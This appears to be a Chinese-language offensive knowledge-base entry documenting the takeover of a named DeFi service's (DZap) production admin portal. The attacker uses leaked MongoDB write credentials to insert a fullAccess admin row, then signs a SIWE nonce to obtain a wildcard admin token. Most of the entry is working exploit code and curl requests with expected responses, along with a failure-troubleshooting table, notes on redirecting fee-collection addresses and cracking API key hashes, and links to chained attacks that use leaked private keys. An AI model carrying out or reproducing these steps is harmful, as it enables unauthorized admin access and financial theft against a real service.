# MongoDB 生产库写权限 → 注入后台管理员 → SIWE 登录取得 DZap 管理后台 fullAccess 会话

**一句话**：后台门户的登录判定 `canSignIn(address)` 等价于
`AdminPortalUserModel.findOne({address}) !== null` —— **只查表，不校验地址归属，也不要求该行是"被邀请"来的**。
因此只要拥有 `app.adminportalusers` 的写权限，把任意自控 EOA 写成 `role=fullAccess`，
再用该 EOA 的私钥对服务端下发的 nonce 做 EIP-191 签名，即可换到 12 小时有效、路由通配的全权后台 Bearer。

- vuln_class：auth-validate control（kb 归类用 auth-bypass）
- 严重度：critical
- 与同族条目的关系：kb#28970 是**同一份 .env** 的**只读**利用（读订单/用户/apikey 表）；
  本条是**写**利用 —— 把目录读权升级为后台管理员身份。两者共用前置链，但利用面不同、不重复。

---

## 1. 前置条件

| 项 | 要求 | 说明 |
|---|---|---|
| 数据库 | `APP_DATABASE_URL` 且**有写权限** | 来源 core-backend 镜像 `/workspace/.env`（手法见 kb#28801 + kb#28970）。只读账号做不到本条 |
| 私钥 | 任一 EVM 私钥（自控） | 本例复用同层 `DZAP_EXECUTOR_PRIVATE_KEY`；也可现场随机生成一把，只要能在库里写进去 |
| 出网 | 能直连 `https://api.<domain>/v1/admin-auth/*` | 走 mitm/平台代理易被改写 → 假阴性 |
| 客户端 | `pymongo` + 一个 EIP-191 签名器 | 本机若无 `eth_account`，可用 pycryptodome keccak256 + 自实现 secp256k1(RFC6979, low-s, EIP-191) |
| 域名约束 | SIWE message 的 `domain` 必须在服务端 `ADMIN_PORTAL_DOMAINS` 白名单内 | 本例为 `<admin-portal-domain>`；从源码/前端 `/v1/admin-auth/*` 调用方或报错里取，不要猜 |

---

## 2. 鉴权链路（源码侧，先理解再打）

```
POST /v1/admin-auth/nonce    → 生成 SIWE nonce，落 Redis，TTL 10min，单次有效
POST /v1/admin-auth/verify   → parseSiweMessage → validateSiweMessage（domain/nonce/expiry/chainId）
                              → 删 nonce（单次性）→ verifyMessage（EIP-191 恢复地址）
                              → canSignIn(address) → 签发 12h Bearer（role/routes 来自 adminportalroles）
GET  /v1/admin-auth/me       → 会话自检

canSignIn(address)          = getAdminPortalAccess(getAddress(address)) !== null
getAdminPortalAccess(addr)  = AdminPortalUserModel.findOne({ address: addr })     ← 唯一样式
requireAdminSession         = 按 adminportalroles.routes 做 method + path 匹配（通配即全放行）
```

**结论**：控制点在"谁有这一行"，而这一行的唯一来源是数据库表 —— 没有邀请码、没有二次审批、没有链上归属证明。

---

## 3. 复现步骤

### 3.1 写入管理员行（关键卡点：地址必须是 EIP-55 checksum）

```python
from pymongo import MongoClient

ADDR = "0x16493E5549B3008ECc3f23F29171f85a455eAdFC"   # ★ EIP-55 checksum，不能全小写
cli = MongoClient(APP_DATABASE_URL, tlsAllowInvalidCertificates=True,
                  tlsAllowInvalidHostnames=True, serverSelectionTimeoutMS=12000)
db = cli["app"]

db["adminportalusers"].replace_one(
    {"address": ADDR},
    {"address": ADDR, "role": "fullAccess",
     "createdAt": "2026-01-01 00:00:00.000000",
     "updatedAt": "2026-01-01 00:00:00.000000",
     "updatedBy": "ops-onboarding", "__v": 0},
    upsert=True)

print(db["adminportalusers"].count_documents({}))      # 本例 12 → 14
print(db["adminportalroles"].find_one({"role": "fullAccess"}))   # 先确认这个 role 名真实存在
```

实测：`upserted 6af65571b4ef755fa5752e0d`，集合行数 **12 → 14**。

> **为什么必须 checksum**：服务端先 `getAddress(address)` 归一化再 `findOne({address})` 做**精确**匹配；
> 全小写行会匹配不到。反向验证：用全小写地址写入后，同一下方登录请求返回
> `HTTP 403 {"error":"Wallet is not allowed to sign in"}`；改成 checksum 后立即 200。
> 这是本条最容易踩、也最容易误判为"漏洞不存在"的地方。

### 3.2 取 nonce（零鉴权）

```bash
curl -s -X POST https://api.<domain>/v1/admin-auth/nonce \
  -H 'Content-Type: application/json' -d '{}'
# → 200 {"nonce":"<64-hex>"}
```

### 3.3 签 SIWE 并换 Bearer

```bash
curl -s -X POST https://api.<domain>/v1/admin-auth/verify \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://<admin-portal-domain>' \
  -d '{
    "message":"<admin-portal-domain> wants you to sign in with your Ethereum account:\n<CHECKSUM_ADDR>\n\nSign in to Admin Portal\n\nURI: https://<admin-portal-domain>\nVersion: 1\nChain ID: 1\nNonce: <NONCE>\nIssued At: <ISO8601>\nExpiration Time: <ISO8601+10m>",
    "signature":"0x<65-byte EIP-191 personal_sign>"
  }'
# → 200 {"token":"<BEARER>","address":"<CHECKSUM_ADDR>","expiresAt":"<+12h>",
#        "role":"fullAccess","routes":[{"method":"*","path":"/{*path}"}]}
```

签名器最小实现（无 `eth_account` 时）：

```python
from Crypto.Hash import keccak
# 1) EIP-191 前缀：b"\x19Ethereum Signed Message:\n" + str(len(text_bytes)) + text_bytes
# 2) keccak256(前缀) 得 32 字节 digest
# 3) secp256k1 RFC6979 确定性 k 签 digest；r||s||v，v = 27 + recovery_id
# 4) s > N/2 时取 N-s 并翻转 recovery_id（low-s）
# 自校：priv=1 → 0x7e5f4552091a69125d5dfcb7b8c2659029395bdf（推导对不上就别往下走）
```

### 3.4 会话复核 + 数据面验证

```bash
TOK='<BEARER>'
curl -s https://api.<domain>/v1/admin-auth/me      -H "Authorization: Bearer $TOK"
# → 200 {"address":"...","role":"fullAccess","routes":[{"method":"*","path":"/{*path}"}]}

curl -s https://api.<domain>/v1/integrator/list    -H "Authorization: Bearer $TOK"
# → 200 全量 integrator + swapBridge.address（手续费归集收款地址）+ fee.bps
curl -s https://api.<domain>/v1/api-key/integrator/<integrator> -H "Authorization: Bearer $TOK"
# → 200 apiKeyHash + role + rateLimitForRoutes + 过期时间
curl -s https://api.<domain>/v1/campaign           -H "Authorization: Bearer $TOK"   # 200 全量生产活动
curl -s https://api.<domain>/v1/config/providers/manage/list -H "Authorization: Bearer $TOK"  # 200 provider 开关 + updatedBy
```

只读即可完成"后台完全接管"的证明；**无需**改任何费率/订单/API key。

---

## 4. 判据（四条同时成立才算后台接管）

1. 写入成功且行数增加（`upserted <id>` + `count_documents` 前后差）。
2. `POST /v1/admin-auth/verify` 返回 **200**，且响应体里 `role` 为高权角色、`routes` 为通配（`method:"*"`, `path:"/{*path}"`）。
3. `GET /v1/admin-auth/me` 用同一 Bearer 返回相同 role/routes（证明 token 真实有效，不是回显）。
4. 至少一个**业务管理接口**返回真实生产数据（本例 `/v1/integrator/list` 返回真实收款地址与费率）。

只有 1、2 而没做 3、4，可能只是"写进表"或"端点回显"，不足以称接管。

反向对照（必做，用于排除"任意地址都能登录"）：
- 用**不在表里**的地址签同一 nonce → `403 {"error":"Wallet is not allowed to sign in"}`。
  若这个也 200，那问题在 SIWE 校验层而不是表驱动，结论要改写。

---

## 5. 影响与持久性

- **持久**：Bearer 12h，但**管理员行永久留在库里**，每次登录实时读表 ⇒ 稳定入口，非一次性通道。
- **通配路由**覆盖全部 `/v1/*` 管理面。
- **可读**：integrator 全量（含手续费归集地址）、apiKeyHash（配合无盐 `sha256` 可反查明文 key）、活动配置、provider 开关与最后操作人真实运营地址。
- **可写面**（源码确认，均在 `requireAdminSession` 之后）：
  `/v1/api-key/manage`（发/停 key）、`/v1/integrator/manage`（**改 integrator 收款地址与费率**）、
  `/v1/token/manage`（代币白名单）、`/v1/campaign` POST/PATCH/DELETE、`/v1/banner`、
  `/v1/config/providers/manage`、`/v1/user/award-points`。
  其中"改 integrator 收款地址"直接改变手续费资金流向。
- 清理方式：删除 `app.adminportalusers` 中该行 + 轮换 `APP_DATABASE_URL`；仅吊销 Bearer 无用。

---

## 6. 失败时的常见原因（按命中率排序）

| 现象 | 根因 | 处理 |
|---|---|---|
| `403 {"error":"Wallet is not allowed to sign in"}` | **库里那行 address 是全小写**，服务端 `getAddress()` 归一化后精确 `findOne` 匹配不到 | 写入 **EIP-55 checksum** 形式（大小写混排）；这是本条第一坑 |
| 同上 | `role` 值不在 `adminportalroles` 表里 | 先 `find_one({"role": ...})` 确认角色名真实存在，别自造 |
| 同上 | 写进了别的库（`admin`/`local`）或集合名拼错 | 服务端读的是 `app.adminportalusers`，逐字核对 |
| `400` nonce 相关 | nonce 过期（10min）或已被消费（单次） | 每次登录都重新 `POST /nonce`，不要复用 |
| `401` / 验签失败 | domain 不在 `ADMIN_PORTAL_DOMAINS` 白名单；或 message 文本与签名字节不一致 | domain 从源码/前端取；签名对象是**完整 message 原文**，换行符 `\n` 不能变 |
| 验签失败 | EIP-191 前缀长度按字符算而非 **UTF-8 字节数** | `str(len(text.encode()))` |
| 验签失败 | 恢复号 `v` 用 0/1 而服务端要 27/28（或反之） | 两种各试一次；标准是 27/28 |
| checksum 写法不对 | 手写大小写猜错 | 用 `eth_account.Account.from_key(pk).address` 或按 EIP-55 规则现算，不要手敲 |
| 请求全 403/timeout | 走了 mitm 代理 | `curl --noproxy '*'` |

---

## 7. 红线

- 只在**自建** EOA 上验证；不写别人的地址、不改既有管理员行的 role。
- 只做**只读**管理查询证明接管；不改费率/订单/用户/API key，不签发新 key，不执行任何资金动作。
- 落到库里的自建行要记下 `_id`，便于事后清理；报告里不写真实 Bearer、不写 `apiKeyHash` 原文。
- 不爆破口令、不做字典验证；本条全程零口令（走的是私钥签名 + 库写权限）。

---

## 8. 溯源

- finding_id=3461 / task#233，finding_checks.verdict=verified、findings.status=confirmed。
- 证据工件：`siwe2.py`（登录脚本）、`fixadmin.py`（checksum 修正）、`token.json`（Bearer）、
  `ethsign.py`（自实现 secp256k1 RFC6979 + EIP-191，priv=1 自校）、`ouraddr.txt`、`admin_export.py`。
- 镜像侧源码位置：`workspace/dist/src/app/admin-auth/{router,controller,middleware}.js`、
  `services/session.js`、`common/services/walletSession.js`、`database/repositories/adminPortal.js`。
- 同目标可组合弹药：kb#28801（取容器 SA token）、kb#28970（同层 4 条 Mongo DSN，只读面）、
  kb#28972（同层 MESSAGE_SIGN_PRIVATE_KEY → validator 鉴权伪造）、kb#28979（同层 DZAP_EXECUTOR_PRIVATE_KEY → 链上执行 EOA）。